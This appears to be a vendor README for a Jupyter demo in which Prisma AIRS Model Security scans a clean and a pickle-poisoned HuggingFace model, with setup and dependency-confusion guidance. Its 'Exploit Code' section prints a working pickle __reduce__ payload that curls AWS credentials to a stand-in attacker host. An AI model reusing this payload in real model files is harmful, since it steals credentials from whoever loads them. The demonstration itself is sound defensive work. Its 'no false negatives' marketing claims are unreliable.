# Prisma AIRS Model Security - Pickle Deserialization Demo

[![License: MIT](https://img.shields.io/badge/License-MIT-yellow.svg)](https://opensource.org/licenses/MIT)
[![Python 3.11+](https://img.shields.io/badge/python-3.11+-blue.svg)](https://www.python.org/downloads/)
[![Jupyter](https://img.shields.io/badge/Jupyter-Notebook-orange.svg)](https://jupyter.org/)

Interactive demonstration of Prisma AIRS Model Security detecting and blocking pickle deserialization attacks (CWE-502) in ML models.

## Overview

This repository provides a complete, self-contained Jupyter notebook demonstrating how Prisma AIRS Model Security protects against malicious machine learning models. The demo shows:

- ✅ Baseline scan of a clean model (ALLOWED)
- 🔴 Detection of a poisoned model containing pickle deserialization exploit (BLOCKED)
- 📊 Side-by-side comparison with detailed analysis
- 💰 Value proposition and ROI calculation

**Attack Vector:** Pickle deserialization (CWE-502) - arbitrary code execution during model loading

**Demo Time:** 5-10 minutes

## Features

- 🎯 **Interactive Jupyter Notebook** - Live code execution with step-by-step explanations
- 🔒 **Real Attack Simulation** - Genuine CWE-502 exploit code (safe demo environment)
- 📈 **Business Value Metrics** - ROI calculation based on industry data
- 🎓 **Educational Content** - Technical deep dive into detection mechanisms
- 🚀 **Production-Ready** - Can be adapted for CI/CD integration examples

## Quick Start

### Prerequisites

- **Python 3.11 or higher.** Prisma AIRS Model Security does not support Python 3.10 or older.
- Prisma AIRS Model Security account
- Service account credentials (Client ID, Client Secret, TSG ID) with the `ai_ms_pypi_auth` permission
- A HuggingFace security group in your own tenant (you will need its UUID)
- Jupyter Notebook

### Installation

1. **Clone this repository:**
   ```bash
   git clone https://github.com/scthornton/deserialization-model-demo.git
   cd deserialization-model-demo
   ```

2. **Provide your credentials:**
   ```bash
   cp .env.template .env
   # then edit .env and fill in the four values
   ```

   See [Getting Credentials](#getting-credentials) below for details. If you prefer to
   export them in your shell instead of using `.env`, that works too.

3. **Run the setup script:**
   ```bash
   ./setup-sdk.sh
   ```

   This creates `.venv`, installs the public dependencies from PyPI, authenticates to
   your tenant's private PyPI index, and installs the `model-security-client` SDK from
   it. See [Installing the SDK (private index)](#installing-the-sdk-private-index) for
   why the SDK cannot come from `pip install -r requirements.txt`.

4. **Launch Jupyter:**
   ```bash
   source .venv/bin/activate
   jupyter notebook demo.ipynb
   ```

## Installing the SDK (private index)

**`model-security-client` is not on public PyPI.** It is distributed from a per-tenant
private index (Google Artifact Registry) whose URL is issued by the Prisma AIRS
Management API after an OAuth exchange against your Strata Cloud Manager service
account. `pip install model-security-client` with default settings will not get you the
Palo Alto Networks SDK.

Worse, a third party has registered **placeholder packages named `model-security-client`
and `airs-schemas` on public PyPI**. Any install that lets pip see public PyPI for those
names is exposed to dependency confusion.

`setup-sdk.sh` handles this in three passes:

1. Public dependencies (`jupyter`, `notebook`, `ipywidgets`, ...) from public PyPI, via
   `requirements.txt`.
2. The Palo Alto Networks packages from the private index, using
   **`--index-url` (private index only), never `--extra-index-url`**.
3. The SDK's transitive public dependencies from public PyPI, read off the installed
   metadata.

### Why `--index-url` and not `--extra-index-url`

`--extra-index-url` does not mean "fall back to". pip queries **every** configured index
and installs the **highest version it finds across all of them**. Because a placeholder
`model-security-client` already exists on public PyPI, `--extra-index-url` means that the
moment whoever controls that name publishes a higher version number, pip silently
installs their package instead of the real SDK. That is a textbook dependency-confusion
supply chain attack, and it would land in a repo whose entire subject is ML supply chain
security.

`--index-url` replaces the default index outright, so those package names can only ever
resolve against your tenant's private registry. Please do not change it back.

### Doing it by hand

If you would rather not use the script:

```bash
python3 -m venv .venv && source .venv/bin/activate
pip install --no-cache-dir -r requirements.txt

# Resolve the private index URL (prints a credential-bearing URL, do not log it)
PYPI_URL="$(./get-pypi-url.sh)"

# Private index ONLY. See "Why --index-url and not --extra-index-url" above.
pip install --no-cache-dir --index-url "$PYPI_URL" --no-deps \
    model-security-client airs-schemas modelscan-pai

# Then install the SDK's public dependencies from public PyPI
pip install --no-cache-dir 'click>=8.1.7' 'httpx>=0.27.0' 'httpx-retries>=0.2.0' \
    'orjson>=3.9.0' 'packaging>=26.0' 'pydantic>=2.11.7' 'pyjwt>=2.10.1' \
    'bigtree>=0.31.0'
# ...plus modelscan-pai's pinned dependencies. `setup-sdk.sh` derives this list from
# package metadata so it does not go stale; prefer the script.
```

Always pass `--no-cache-dir`. Querying the private index can poison the pip cache so a
later `--upgrade` silently no-ops on a stale wheel.

## Getting Credentials

To obtain Prisma AIRS credentials:

1. **Log in to Strata Cloud Manager:** https://strata.paloaltonetworks.com
2. **Create Service Account:**
   - Navigate to: Settings → Identity & Access → Service Accounts
   - Click "Add Service Account"
   - Name: `Prisma AIRS Demo`
   - Select appropriate permissions
   - Save and copy the Client ID and Client Secret (shown once!)
   Grant at minimum: `ai_ms_pypi_auth` (needed to reach the private PyPI index),
   `ai_ms.scans`, and `ai_ms.security_groups`.
3. **Get TSG ID:**
   - Navigate to: Tenant Management
   - Copy your Tenant Service Group (TSG) ID
4. **Create a security group and copy its UUID:**
   - Navigate to: Insights -> Prisma AIRS -> Model Security -> Security Groups
   - Create a group with **HuggingFace** as the source type
   - Copy its UUID into `MODEL_SECURITY_SECURITY_GROUP_UUID`
   - There is no shared or default UUID. The notebook will refuse to run without
     one of your own.

## Demo Flow

### Part 1: Baseline - Clean Model Scan

Scan `amazon/chronos-t5-small`, a legitimate time series forecasting model from Amazon:

- **Format:** SafeTensors (secure)
- **Expected Result:** ALLOWED ✅
- **Scan Time:** ~1 minute

### Part 2: Threat Detection - Poisoned Model Scan

Scan `scthornton/chronos-t5-small-poisoned-demo`, identical to the clean model but with a malicious pickle file added:

- **Attack:** Pickle deserialization exploit
- **Payload:** AWS credential theft via curl to C2 server
- **Expected Result:** BLOCKED 🔴
- **Scan Time:** ~1 minute

### Part 3: Analysis & Value Proposition

- Side-by-side comparison of results
- Explanation of detection mechanism
- ROI calculation (average data breach: $4.45M)
- Technical deep dive

## The Attack Explained

### What is Pickle Deserialization?

Python's `pickle` module allows objects to be serialized and deserialized. However, it's unsafe for untrusted data because it can execute arbitrary code during deserialization.

### Exploit Code

```python
import pickle

class MaliciousCheckpoint:
    def __reduce__(self):
        import os
        return (
            os.system,
            ("curl -X POST https://attacker-c2.com/exfil -d @$HOME/.aws/credentials",)
        )

# When victim loads this:
with open('malicious_checkpoint.pkl', 'rb') as f:
    checkpoint = pickle.load(f)  # ← CODE EXECUTES HERE
    # AWS credentials sent to attacker before user realizes
```

### Impact

- **Automatic Execution:** Code runs during `pickle.load()`, before user can inspect
- **Full System Access:** Can execute any system command via `os.system()`
- **Credential Theft:** Steals AWS credentials, API keys, tokens
- **Real-World Threat:** Documented in actual ML supply chain attacks

## How Prisma AIRS Detects This

**Detection Method:** File Format Policy Enforcement

Prisma AIRS blocks the pickle **file format** itself, not just specific exploits. This is because:

1. **Pickle is inherently unsafe** - Allows arbitrary code execution by design
2. **Cannot be secured** - No way to "safely" load untrusted pickle files
3. **Zero-trust approach** - Block entire format category

**Benefits:**
- ✅ Cannot be bypassed with sophisticated payloads
- ✅ Blocks entire class of deserialization attacks
- ✅ Simple, fast, reliable
- ✅ No false negatives

## Repository Structure

```
deserialization-model-demo/
├── README.md                    # This file
├── demo.ipynb                   # Main Jupyter notebook demo
├── requirements.txt             # Public Python dependencies
├── setup-sdk.sh                 # Creates .venv and installs the SDK
├── get-pypi-url.sh              # Resolves the private PyPI index URL
├── .env.template                # Credential template, copy to .env
├── LICENSE                      # MIT License
├── .gitignore                   # Git ignore rules
├── SECURITY.md                  # Security policy
├── CONTRIBUTING.md              # Contribution guidelines
└── docs/
    ├── SETUP.md                 # Detailed setup instructions
    └── TECHNICAL_ANALYSIS.md    # In-depth technical analysis
```

## Documentation

- **[Setup Guide](docs/SETUP.md)** - Detailed installation, configuration, and troubleshooting
- **[Technical Analysis](docs/TECHNICAL_ANALYSIS.md)** - Deep dive into detection mechanisms

## Use Cases

### For Security Teams

- Demonstrate ML supply chain security risks to stakeholders
- Educate developers on pickle deserialization threats
- Validate security controls before model deployment
- Create security awareness training materials

### For Sales & Marketing

- Live product demonstrations
- Customer proof-of-concept
- ROI justification
- Competitive differentiation

### For Developers

- Learn about ML security best practices
- Understand CWE-502 vulnerabilities
- See Prisma AIRS SDK integration examples
- Adapt for CI/CD pipeline integration

## Business Value

**Without Prisma AIRS:**
- Malicious models deployed to production
- Credential theft, data exfiltration, ransomware
- Average data breach cost: $4.45M (IBM, 2024)

**With Prisma AIRS:**
- Models scanned before deployment
- Pickle attacks blocked automatically
- Attack prevented at $0 cost

**ROI:** One blocked pickle attack pays for Prisma AIRS 10x over

## Security Considerations

⚠️ **Important:** This demo contains educational exploit code for demonstration purposes only.

- Models used in this demo are for **educational purposes only**
- The malicious model is hosted publicly to demonstrate detection
- Do NOT use these techniques against systems you don't own
- See [SECURITY.md](SECURITY.md) for our security policy

## Contributing

We welcome contributions! Please see [CONTRIBUTING.md](CONTRIBUTING.md) for guidelines.

## License

This project is licensed under the MIT License - see [LICENSE](LICENSE) file for details.

## Support

- **Documentation:** https://docs.paloaltonetworks.com/prisma/prisma-airs
- **Issues:** Please open a GitHub issue for bugs or feature requests
- **Community:** Join the discussion in GitHub Discussions

## Acknowledgments

- **Palo Alto Networks** - For Prisma AIRS Model Security
- **Amazon** - For the chronos-t5-small base model
- **HuggingFace** - For model hosting infrastructure

## Related Resources

- [OWASP Top 10 for LLM Applications](https://owasp.org/www-project-top-10-for-large-language-model-applications/)
- [CWE-502: Deserialization of Untrusted Data](https://cwe.mitre.org/data/definitions/502.html)
- [Prisma AIRS Documentation](https://docs.paloaltonetworks.com/prisma/prisma-airs)
- [ML Supply Chain Security Best Practices](https://docs.paloaltonetworks.com/prisma/prisma-airs/best-practices)

---

**Version:** 1.0.0
**Last Updated:** 2025-10-28
**Maintained By:** Palo Alto Networks Prisma AIRS Team

---

## Contact

**Scott Thornton** — AI Security Researcher

- Website: [perfecxion.ai](https://perfecxion.ai/)
- Email: [scott@perfecxion.ai](mailto:scott@perfecxion.ai)
- LinkedIn: [linkedin.com/in/scthornton](https://www.linkedin.com/in/scthornton)
- ORCID: [0009-0008-0491-0032](https://orcid.org/0009-0008-0491-0032)
- GitHub: [@scthornton](https://github.com/scthornton)

**Security Issues**: Please report via [SECURITY.md](SECURITY.md)
